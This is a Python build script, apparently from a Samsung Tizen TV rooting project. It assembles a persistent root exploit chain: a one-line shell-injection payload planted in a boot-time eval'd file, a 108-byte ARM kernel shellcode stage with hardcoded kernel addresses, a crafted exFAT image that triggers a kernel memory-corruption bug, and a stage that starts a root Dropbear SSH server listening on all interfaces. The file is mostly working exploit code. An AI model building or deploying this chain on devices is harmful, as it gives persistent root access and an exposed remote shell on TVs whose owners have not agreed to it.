#!/usr/bin/env python3
"""Build a USB-free persistent Samsung TV root payload.

The signed /usr/bin/keymap_update.sh script loads /var/lib/xkb/cache_version.txt
into an eval'd shell variable at boot. On the tested Tizen 5 Muse.M firmware,
/var/lib/xkb resolves to the persistent /opt/var/lib/xkb, so replacing that
file with a one-line payload lets boot-time root mount an exFAT trigger image
through a loop device and enumerate it. That readdir fires the same ffsReadDir
kernel exploit used by the USB stick.

The compact 108-byte kernel stage patches UEP with a branch to an in-cave stub,
restores SP inside the task's 8 KiB kernel stack, runs signed /bin/sh -c
'. /opt/tv-root/s' to start Dropbear, and calls do_exit(0) instead of parking
the trigger thread. Exiting avoids the parked-readdir standby hang tracked in
issue #7; the cave ROP entry is advanced by 8 bytes so the exploit skips the
UEP stub at the stage base.

This is a USB-free persistence companion to the USB bootstrap, not a
replacement exploit. It follows the same trigger and cave design discussed in
issue #3, using the loop-mounted trigger image rather than a VDFS raw-sector
hook.

Outputs (default out/persistent/):
  trigger.img      8 MiB exFAT trigger for loop mounting
  stage1.sh        idempotent persistent boot stage
  s                short-name copy of stage1.sh for the compact kernel stage
  cache_version.txt boot hook payload for /opt/var/lib/xkb/cache_version.txt
  kernel-stage.bin compact 108-byte kernel stage
  cave-blob.bin    cave blob with the stage embedded at offset 152
  manifest.json    build metadata and verification hashes (no key material)

Installation and rollback are documented in docs/PERSISTENT-BOOT.md.
"""

from __future__ import annotations

import argparse
import hashlib
import importlib.util
import ipaddress
import json
import math
import re
import shutil
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
REPO = HERE.parent
DEFAULT_OUT_DIR = REPO / "out" / "persistent"
DEFAULT_ROOT_DIR = "/opt/tv-root"
USB_GUARD_SECONDS = 25

CAVE_INJECT_OFFSET = 1420
UEP_PUTS = (
    (528, 0xC00083D8),
    (548, 0xC0008428),
    (552, 0xC0008E00),
    (556, 0xC053107C),
)

TV_COHERENT = 0xC001CEE8
TV_UMH = 0xC003A2E4
TV_DO_EXIT = 0xC0028AB8
TV_UEP = 0xC01D49B8
TV_STAGE_BASE = 0xC0008470
TV_STAGE_ENTRY = TV_STAGE_BASE + 8
TV_SAVED_STACK_SLOT = 0xC0008D00
TV_KERNEL_SH = 0xC058724C
TV_STAGE_MAX_BYTES = 108
CAVE_STAGE_OFFSET = 152
CAVE_STAGE0_JUMP_OFFSET = 124
CAVE_STAGE0_JUMP_PATCH = 0xE284F008
CAVE_FLUSH_FRAME_OFFSET = 132
CAVE_STAGE_ENTRY_DELTA = TV_STAGE_ENTRY - TV_STAGE_BASE
UNINAME_TO_STACK_TOP = 1716
PERSISTENT_MAX_FRAGMENTS = 56

SYSTEMD_WAIT = """# /sbin/init.wrapper starts run_enlightenment.sh just before exec'ing systemd.
# Wait for PID 1 to exec systemd, then wait until it accepts daemon-reload.
_wait=0
while [ "$(cat /proc/1/comm 2>/dev/null)" != "systemd" ]; do
    _wait=$((_wait + 1))
    if [ "$_wait" -ge 60 ]; then
        log "PID 1 did not exec systemd within 60s; will retry next boot"
        exit 1
    fi
    /bin/sleep 1
done
_wait=0
while ! systemctl daemon-reload >/dev/null 2>&1; do
    _wait=$((_wait + 1))
    if [ "$_wait" -ge 60 ]; then
        log "systemd unavailable after 60s; will retry next boot"
        exit 1
    fi
    /bin/sleep 1
done
"""


class BuildError(RuntimeError):
    pass


def _load_module(path: Path, name: str):
    if not path.is_file():
        raise BuildError(f"missing repository tool: {path}")
    spec = importlib.util.spec_from_file_location(name, path)
    if spec is None or spec.loader is None:
        raise BuildError(f"cannot load module: {path}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _sha256_file(path: Path) -> str:
    return _sha256_bytes(path.read_bytes())


def _run(cmd: list[object]) -> None:
    printable = " ".join(str(item) for item in cmd)
    print(f"  $ {printable}")
    result = subprocess.run([str(item) for item in cmd], check=False)
    if result.returncode != 0:
        raise BuildError(f"command failed with exit code {result.returncode}: {printable}")


def _require_tools() -> None:
    for tool in ("arm-none-eabi-as", "arm-none-eabi-ld", "arm-none-eabi-objcopy"):
        if not shutil.which(tool):
            raise BuildError(f"missing required tool: {tool}")


def _arm_branch(from_addr: int, to_addr: int, *, link: bool = False) -> int:
    delta = to_addr - (from_addr + 8)
    if delta & 3:
        raise BuildError(f"unaligned ARM branch: {from_addr:#x} -> {to_addr:#x}")
    if not (-(1 << 25) <= delta < (1 << 25)):
        raise BuildError(f"ARM branch out of range: {from_addr:#x} -> {to_addr:#x}")
    opcode = 0xEB000000 if link else 0xEA000000
    return opcode | ((delta >> 2) & 0xFFFFFF)


def build_kernel_stage(out_path: Path, root_dir: str) -> bytes:
    branch_insn = _arm_branch(TV_UEP, TV_STAGE_BASE)
    saved_sp_offset = TV_SAVED_STACK_SLOT - (TV_STAGE_BASE + 0x1C + 8)
    if not 0 <= saved_sp_offset <= 0xFFF:
        raise BuildError(f"stack slot PC-relative offset out of range: {saved_sp_offset:#x}")
    command = f". {root_dir}/s"
    source = f""".syntax unified
.arm
.section .text
.global _start
_start:
    mov     r0, #2
    bx      lr
    ldr     r0, uep_lit
    ldr     r1, patch_lit
    str     r1, [r0]
    add     r1, r0, #4
    bl      {TV_COHERENT:#x}
    ldr     sp, [pc, #{saved_sp_offset:#x}]
    sub     sp, sp, #256
    adr     r1, argv+4
    ldr     r0, [r1, #-4]!
    mov     r2, #0
    mov     r3, #0
    bl      {TV_UMH:#x}
    mov     r0, #1
    sub     r0, r0, #1
    bl      {TV_DO_EXIT:#x}
    .balign 4, 0x41
uep_lit:
    .word   {TV_UEP:#010x}
patch_lit:
    .word   {branch_insn:#010x}
arg_c:
    .asciz  "-c"
command:
    .asciz  "{command}"
    .balign 4, 0x41
argv:
    .word   {TV_KERNEL_SH:#010x}
    .word   arg_c
    .word   command
"""
    asm = shutil.which("arm-none-eabi-as")
    ld = shutil.which("arm-none-eabi-ld")
    objcopy = shutil.which("arm-none-eabi-objcopy")
    with tempfile.TemporaryDirectory(prefix="tv-persist-asm-") as tmp:
        src = Path(tmp) / "stage.S"
        obj = Path(tmp) / "stage.o"
        elf = Path(tmp) / "stage.elf"
        src.write_text(source, encoding="ascii")
        _run([asm, "-march=armv7-a", src, "-o", obj])
        _run([ld, f"-Ttext={TV_STAGE_BASE:#x}", obj, "-o", elf])
        _run([objcopy, "-O", "binary", "-j", ".text", elf, out_path])
    blob = out_path.read_bytes()
    zeros = [
        i
        for i in range(0, len(blob), 2)
        if struct.unpack_from("<H", blob, i)[0] == 0
    ]
    if zeros:
        raise BuildError(f"kernel stage contains zero halfwords at {[hex(x) for x in zeros]}")
    print(f"[+] kernel stage: {len(blob)} bytes, zero_halfwords=[]")
    return blob


def verify_kernel_stage(blob: bytes, root_dir: str) -> None:
    # 108 bytes is the largest 4-byte-aligned stage that keeps the
    # 56-fragment trigger inside the uniname-to-stack-top window.
    if len(blob) > TV_STAGE_MAX_BYTES:
        raise BuildError(
            f"kernel stage is {len(blob)} bytes; safe maximum is {TV_STAGE_MAX_BYTES} "
            "(use a shorter --root-dir or leave the default /opt/tv-root)"
        )
    if len(blob) % 4:
        raise BuildError("kernel stage length must be 4-byte aligned")
    zeros = [
        i
        for i in range(0, len(blob), 2)
        if struct.unpack_from("<H", blob, i)[0] == 0
    ]
    if zeros:
        raise BuildError(f"kernel stage contains zero halfwords at {[hex(x) for x in zeros]}")

    branch_insn = _arm_branch(TV_UEP, TV_STAGE_BASE)
    saved_sp_offset = TV_SAVED_STACK_SLOT - (TV_STAGE_BASE + 0x1C + 8)
    argv_offset = len(blob) - 12
    argv_adr_delta = argv_offset + 4 - (0x24 + 8)
    if not (0 <= argv_adr_delta < 0x1000 and argv_adr_delta % 4 == 0):
        raise BuildError(f"invalid argv ADR delta: {argv_adr_delta:#x}")
    expected_words = {
        0x00: 0xE3A00002,
        0x04: 0xE12FFF1E,
        0x18: _arm_branch(TV_STAGE_BASE + 0x18, TV_COHERENT, link=True),
        0x1C: 0xE59FD000 | saved_sp_offset,
        0x20: 0xE24DDC01,
        0x24: 0xE28F1000 | argv_adr_delta,
        0x28: 0xE5310004,
        0x2C: 0xE3A02000,
        0x30: 0xE3A03000,
        0x34: _arm_branch(TV_STAGE_BASE + 0x34, TV_UMH, link=True),
        0x38: 0xE3A00001,
        0x3C: 0xE2400001,
        0x40: _arm_branch(TV_STAGE_BASE + 0x40, TV_DO_EXIT, link=True),
        0x44: TV_UEP,
        0x48: branch_insn,
    }
    for offset, expected in expected_words.items():
        if len(blob) < offset + 4:
            raise BuildError(f"kernel stage too short for word at {offset:#x}")
        actual = struct.unpack_from("<I", blob, offset)[0]
        if actual != expected:
            raise BuildError(
                f"kernel stage word mismatch at {offset:#x}: {actual:#010x} != {expected:#010x}"
            )

    argv0, argv1, argv2 = struct.unpack_from("<3I", blob, argv_offset)
    if argv0 != TV_KERNEL_SH:
        raise BuildError(f"unexpected argv[0]: {argv0:#010x}")
    arg_c_offset = argv1 - TV_STAGE_BASE
    command_offset = argv2 - TV_STAGE_BASE
    if not (0 <= arg_c_offset <= len(blob) - 3) or blob[arg_c_offset : arg_c_offset + 3] != b"-c\x00":
        raise BuildError("argv[1] does not point to the in-stage -c string")
    command = f". {root_dir}/s".encode("ascii") + b"\x00"
    if not (0 <= command_offset <= len(blob) - len(command)) or blob[
        command_offset : command_offset + len(command)
    ] != command:
        raise BuildError("argv[2] does not point to the in-stage persistent command string")
    print(
        f"[+] kernel stage verified: {len(blob)} bytes, UEP branch {branch_insn:#010x}, "
        f"stack slot {TV_SAVED_STACK_SLOT:#010x}, argv ends at stage boundary"
    )


def build_stage1(root_dir: str, dropbear_bind: str) -> bytes:
    module = _load_module(HERE / "mk_usb_stick.py", "mk_usb_stick")
    text = module.stage1_script(False)

    replacements = [
        (
            "MARKER=/tmp/.samsung-usb-rooted",
            "MARKER=/tmp/.samsung-tv-rooted",
        ),
        (
            "# Atomic boot guard: several media workers can race through the vulnerable\n"
            "# directory before p1 is detached. Exactly one stage proceeds.\n",
            "# Atomic boot guard: the persistent boot hook runs at most once per boot.\n",
        ),
        (
            "# Detach the trigger before doing slower hashing/service work. The filesystem\n"
            "# and p2 remain present; a failed install retries after the next reboot.\n"
            "umount -l /opt/media/USBDriveA1 2>/dev/null || true\n",
            "",
        ),
        (
            'log "stage acquired boot guard; p1 detached"',
            'log "persistent stage acquired boot guard"',
        ),
        (
            'P2="${P2:-${0%/*}}"',
            f'P2="${{P2:-{root_dir}}}"',
        ),
        (
            "Description=Dropbear root SSH from USB bootstrap",
            "Description=Dropbear root SSH (persistent)",
        ),
        (
            "systemctl daemon-reload\n",
            SYSTEMD_WAIT,
        ),
        (
            'log "dropbear active; changed=$CHANGED"\nexit 0\n',
            '[ -r "$P2/post-boot.sh" ] && /bin/bash -s < "$P2/post-boot.sh" || true\n'
            'log "dropbear active; changed=$CHANGED"\nexit 0\n',
        ),
    ]
    for old, new in replacements:
        if old not in text:
            raise BuildError(f"stage1 template missing expected text: {old[:80]!r}")
        text = text.replace(old, new, 1)

    if dropbear_bind != "0.0.0.0":
        old_bind = "-p 0.0.0.0:22"
        if old_bind not in text:
            raise BuildError("stage1 template missing Dropbear bind option")
        text = text.replace(old_bind, f"-p {dropbear_bind}:22", 1)

    data = text.encode("utf-8")
    if b"\r" in data:
        raise BuildError("generated stage1.sh contains CR characters")
    if b"/opt/media/USBDriveA" in data:
        raise BuildError("generated stage1.sh still references USB media path")
    for marker in (
        b"dropbear-root.service",
        f"-p {dropbear_bind}:22".encode("ascii"),
        b"MARKER=/tmp/.samsung-tv-rooted",
        f'P2="${{P2:-{root_dir}}}"'.encode("ascii"),
        b"systemctl daemon-reload",
        b"/proc/1/comm",
        b'[ -r "$P2/post-boot.sh" ] && /bin/bash -s < "$P2/post-boot.sh" || true',
    ):
        if marker not in data:
            raise BuildError(f"generated stage1.sh missing expected marker: {marker!r}")
    print(f"[+] stage1.sh: {len(data)} bytes, no CR, persistent markers verified")
    return data


def make_hook_payload(root_dir: str) -> str:
    # /etc/modprobe.d overrides exfat_fs/exfat_core with a failing VDLinux
    # path, so load the shipped signed modules directly. The 25-second delay
    # lets a recovery USB stick win: if sda appears, the persistent trigger
    # stays out of the way.
    return (
        f"x'; ( /bin/sleep {USB_GUARD_SECONDS}; "
        "/bin/grep -q sda /proc/partitions && exit 0; "
        "/bin/mkdir /tmp/.tv-root-triggered 2>/dev/null || exit 0; "
        "/bin/grep -q ^exfat_core /proc/modules || /sbin/insmod /lib/modules/4.1.10/kernel/exfat_core.ko; "
        "/bin/grep -q ^exfat_fs /proc/modules || /sbin/insmod /lib/modules/4.1.10/kernel/exfat_fs.ko; "
        "L=$(/sbin/losetup -f); "
        f"/sbin/losetup -r $L {root_dir}/trigger.img; "
        "/bin/mkdir -p /run/tv-trigger; "
        "/bin/mount -t exfat -o ro $L /run/tv-trigger; "
        "/bin/ls /run/tv-trigger ) "
        f">{root_dir}/boot.log 2>&1 </dev/null & exit 0; #"
    )


def verify_hook(payload: str, root_dir: str) -> None:
    if "\n" in payload or "\r" in payload:
        raise BuildError("hook payload must be a single line")
    if payload.count("'") != 1:
        raise BuildError("hook payload must contain exactly one single quote")
    for marker in (
        f"{root_dir}/trigger.img",
        f"/bin/sleep {USB_GUARD_SECONDS};",
        "/bin/grep -q sda /proc/partitions && exit 0;",
        "/bin/ls /run/tv-trigger",
        "exit 0; #",
        "/bin/mkdir /tmp/.tv-root-triggered",
        "/sbin/insmod /lib/modules/4.1.10/kernel/exfat_core.ko",
        "/sbin/insmod /lib/modules/4.1.10/kernel/exfat_fs.ko",
    ):
        if marker not in payload:
            raise BuildError(f"hook payload missing expected marker: {marker!r}")
    print(f"[+] hook payload: {len(payload)} bytes, single line, eval-safe")


def verify_cave_blob(cave_path: Path, stage_blob: bytes) -> None:
    cave = cave_path.read_bytes()
    if len(stage_blob) % 4:
        raise BuildError("kernel stage length must be 4-byte aligned")
    if len(cave) < CAVE_STAGE_OFFSET + len(stage_blob):
        raise BuildError("cave blob is smaller than the embedded kernel stage")
    if len(cave) != CAVE_STAGE_OFFSET + len(stage_blob):
        raise BuildError(
            "cave blob has trailing bytes after the kernel stage; argv NULL terminator would be corrupted"
        )
    if cave[CAVE_STAGE_OFFSET : CAVE_STAGE_OFFSET + len(stage_blob)] != stage_blob:
        raise BuildError(f"kernel stage is not embedded at cave offset {CAVE_STAGE_OFFSET}")
    jump = struct.unpack_from("<I", cave, CAVE_STAGE0_JUMP_OFFSET)[0]
    if jump != CAVE_STAGE0_JUMP_PATCH:
        raise BuildError(
            f"cave ROP entry jump is {jump:#010x}, expected {CAVE_STAGE0_JUMP_PATCH:#010x}"
        )
    flush_base, flush_end = struct.unpack_from("<2I", cave, CAVE_FLUSH_FRAME_OFFSET)
    if flush_base != TV_STAGE_BASE or flush_end != TV_STAGE_BASE + len(stage_blob):
        raise BuildError(
            f"cave flush range is {flush_base:#010x}..{flush_end:#010x}, "
            f"expected {TV_STAGE_BASE:#010x}..{TV_STAGE_BASE + len(stage_blob):#010x}"
        )
    print(
        f"[+] cave blob: {len(cave)} bytes, stage at offset {CAVE_STAGE_OFFSET}, "
        f"ROP entry {TV_STAGE_ENTRY:#010x}"
    )


def _exfat_boot_checksum(boot_region: bytes) -> int:
    checksum = 0
    for index, byte in enumerate(boot_region):
        if index in (106, 107, 112):
            continue
        checksum = ((0x80000000 if checksum & 1 else 0) + (checksum >> 1) + byte) & 0xFFFFFFFF
    return checksum


def verify_trigger_partition(
    p1_path: Path,
    *,
    trigger_mb: int,
    num_ext: int,
    cave_blob: Path,
) -> str:
    data = p1_path.read_bytes()
    expected_size = trigger_mb * 1024 * 1024
    if len(data) != expected_size:
        raise BuildError(f"p1 size mismatch: {len(data)} != {expected_size}")
    if data[3:11] != b"EXFAT   ":
        raise BuildError("p1 is missing the EXFAT OEM signature")
    for sector in range(10):
        if data[sector * 512 + 510 : sector * 512 + 512] != b"\x55\xAA":
            raise BuildError(f"p1 boot sector {sector} is missing 0xAA55")
    boot_checksum = _exfat_boot_checksum(data[: 11 * 512])
    expected_checksum_sector = struct.pack("<I", boot_checksum) * (512 // 4)
    if data[11 * 512 : 12 * 512] != expected_checksum_sector:
        raise BuildError("p1 exFAT boot checksum mismatch")
    if data[12 * 512 : 24 * 512] != data[0 : 12 * 512]:
        raise BuildError("p1 exFAT backup boot region mismatch")

    sector_size = 1 << data[108]
    cluster_bytes = sector_size * (1 << data[109])
    if sector_size != 512:
        raise BuildError(f"unexpected exFAT sector size: {sector_size}")
    if data[110] != 1:
        raise BuildError("p1 exFAT image must contain one FAT")
    fat_offset = struct.unpack_from("<I", data, 80)[0]
    heap_offset = struct.unpack_from("<I", data, 88)[0]
    cluster_count = struct.unpack_from("<I", data, 92)[0]
    root_cluster = struct.unpack_from("<I", data, 96)[0]

    def cluster_offset(cluster: int) -> int:
        return heap_offset * sector_size + (cluster - 2) * cluster_bytes

    def fat_entry(cluster: int) -> int:
        return struct.unpack_from("<I", data, fat_offset * sector_size + cluster * 4)[0]

    root_data = bytearray()
    seen: set[int] = set()
    cluster = root_cluster
    while True:
        if cluster < 2 or cluster >= cluster_count + 2 or cluster in seen:
            raise BuildError(f"invalid p1 root cluster chain at {cluster}")
        seen.add(cluster)
        offset = cluster_offset(cluster)
        root_data.extend(data[offset : offset + cluster_bytes])
        nxt = fat_entry(cluster)
        if nxt >= 0xFFFFFFF8:
            break
        cluster = nxt

    crafted_payload: bytes | None = None
    crafted_name_entries = 0
    index = 0
    while index + 32 <= len(root_data):
        entry = bytes(root_data[index : index + 32])
        entry_type = entry[0]
        if entry_type == 0x00:
            break
        if entry_type == 0x85:
            secondary_count = entry[1]
            set_entries = [
                bytes(root_data[index + 32 * offset : index + 32 * (offset + 1)])
                for offset in range(1, secondary_count + 1)
                if index + 32 * (offset + 1) <= len(root_data)
            ]
            if len(set_entries) == secondary_count and secondary_count >= 3:
                stream = set_entries[0]
                names = set_entries[1:]
                if stream[0] == 0xC0 and all(name_entry[0] == 0xC1 for name_entry in names):
                    if secondary_count == num_ext:
                        crafted_payload = b"".join(name_entry[2:32] for name_entry in names)
                        crafted_name_entries = len(names)
                        break
        index += 32

    if crafted_payload is None:
        raise BuildError(f"crafted exFAT file-set with num_ext={num_ext} not found in p1")
    if crafted_name_entries != num_ext - 1:
        raise BuildError(
            f"unexpected crafted name-entry count: {crafted_name_entries} != {num_ext - 1}"
        )
    for offset, expected_value in UEP_PUTS:
        actual = struct.unpack_from("<I", crafted_payload, offset)[0]
        if actual != expected_value:
            raise BuildError(
                f"payload put mismatch at {offset}: {actual:#010x} != {expected_value:#010x}"
            )
    cave = cave_blob.read_bytes()
    if crafted_payload[CAVE_INJECT_OFFSET : CAVE_INJECT_OFFSET + len(cave)] != cave:
        raise BuildError(f"cave blob is not present at payload offset {CAVE_INJECT_OFFSET}")
    print(
        f"[+] verified trigger partition: exFAT checksum ok, root payload {len(crafted_payload)} bytes, "
        f"{crafted_name_entries} name entries at num_ext={num_ext}"
    )
    return _sha256_bytes(data)


def build(args: argparse.Namespace) -> dict[str, object]:
    out_dir = args.out_dir.resolve()
    root_dir = args.root_dir.rstrip("/") or "/"
    if not re.fullmatch(r"/[A-Za-z0-9._/-]+", root_dir) or "//" in root_dir:
        raise BuildError("--root-dir must be an absolute POSIX path without shell metacharacters")
    try:
        ipaddress.IPv4Address(args.dropbear_bind)
    except ValueError as exc:
        raise BuildError("--dropbear-bind must be an IPv4 address") from exc

    _require_tools()
    if out_dir.exists() and any(out_dir.iterdir()) and not args.force:
        raise BuildError(f"{out_dir} is not empty (use --force)")
    out_dir.mkdir(parents=True, exist_ok=True)

    trigger_path = out_dir / "trigger.img"
    stage1_path = out_dir / "stage1.sh"
    short_stage_path = out_dir / "s"
    hook_path = out_dir / "cache_version.txt"
    manifest_path = out_dir / "manifest.json"
    kernel_stage_path = out_dir / "kernel-stage.bin"
    cave_path = out_dir / "cave-blob.bin"

    stage1_bytes = build_stage1(root_dir, args.dropbear_bind)
    stage1_path.write_bytes(stage1_bytes)
    short_stage_path.write_bytes(stage1_bytes)

    kernel_stage = build_kernel_stage(kernel_stage_path, root_dir)
    verify_kernel_stage(kernel_stage, root_dir)

    _run(
        [
            sys.executable,
            HERE / "build_cave_blob.py",
            "--profile",
            "tv",
            "--payload",
            kernel_stage_path,
            "--stage-entry-delta",
            str(CAVE_STAGE_ENTRY_DELTA),
            "--out",
            cave_path,
        ]
    )
    verify_cave_blob(cave_path, kernel_stage)
    cave_size = cave_path.stat().st_size
    num_ext = math.ceil((CAVE_INJECT_OFFSET + cave_size) / 30) + 1
    fragments = num_ext - 1
    worst_case_write = 30 * fragments + 2
    stack_margin = UNINAME_TO_STACK_TOP - worst_case_write
    if fragments > PERSISTENT_MAX_FRAGMENTS or stack_margin < 0:
        raise BuildError(
            f"trigger writes {worst_case_write} bytes from uniname across {fragments} fragments; "
            f"refusing (limit {UNINAME_TO_STACK_TOP} bytes, target <= {PERSISTENT_MAX_FRAGMENTS} fragments)"
        )
    print(
        f"[+] trigger sizing: cave={cave_size} bytes, num_ext={num_ext}, fragments={fragments}, "
        f"worst-case write={worst_case_write} bytes, stack margin={stack_margin} bytes"
    )

    trigger_cmd: list[object] = [
        sys.executable,
        HERE / "mk_trigger.py",
        trigger_path,
        "--size-mb",
        str(args.trigger_mb),
        "--num-ext",
        str(num_ext),
    ]
    for offset, value in UEP_PUTS:
        trigger_cmd += ["--put", f"{offset}:{value:08x}"]
    trigger_cmd += ["--inject-allow-zero", f"{CAVE_INJECT_OFFSET}:{cave_path}"]
    _run(trigger_cmd)

    trigger_sha = verify_trigger_partition(
        trigger_path,
        trigger_mb=args.trigger_mb,
        num_ext=num_ext,
        cave_blob=cave_path,
    )
    if trigger_sha != _sha256_file(trigger_path):
        raise BuildError("trigger SHA-256 mismatch")

    hook_payload = make_hook_payload(root_dir)
    verify_hook(hook_payload, root_dir)
    hook_path.write_text(hook_payload + "\n", encoding="ascii")

    manifest = {
        "root_dir": root_dir,
        "dropbear_bind": args.dropbear_bind,
        "usb_guard_seconds": USB_GUARD_SECONDS,
        "trigger_img": {
            "path": str(trigger_path),
            "size": trigger_path.stat().st_size,
            "sha256": trigger_sha,
            "num_ext": num_ext,
            "fragments": fragments,
            "worst_case_write_bytes": worst_case_write,
            "stack_margin_bytes": stack_margin,
        },
        "stage1_sh": {
            "path": str(stage1_path),
            "size": len(stage1_bytes),
            "sha256": _sha256_bytes(stage1_bytes),
        },
        "stage1_s": {
            "path": str(short_stage_path),
            "size": len(stage1_bytes),
            "sha256": _sha256_bytes(stage1_bytes),
        },
        "cache_version_txt": {
            "path": str(hook_path),
            "size": hook_path.stat().st_size,
            "sha256": _sha256_file(hook_path),
        },
        "kernel_stage": {
            "path": str(kernel_stage_path),
            "size": len(kernel_stage),
            "sha256": _sha256_bytes(kernel_stage),
        },
        "cave_blob": {
            "path": str(cave_path),
            "size": cave_size,
            "sha256": _sha256_file(cave_path),
        },
    }
    manifest_path.write_text(json.dumps(manifest, indent=2) + "\n", encoding="ascii")
    print(f"[+] wrote persistent artifacts under {out_dir}")
    return manifest


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out-dir", type=Path, default=DEFAULT_OUT_DIR)
    parser.add_argument("--root-dir", default=DEFAULT_ROOT_DIR,
                        help="persistent payload directory on the TV (default: /opt/tv-root)")
    parser.add_argument("--trigger-mb", type=int, default=8)
    parser.add_argument("--dropbear-bind", default="0.0.0.0",
                        help="IPv4 address for the persistent Dropbear listener (default: 0.0.0.0)")
    parser.add_argument("--force", action="store_true")
    args = parser.parse_args()
    try:
        build(args)
    except BuildError as exc:
        print(f"error: {exc}", file=sys.stderr)
        raise SystemExit(1)


if __name__ == "__main__":
    main()
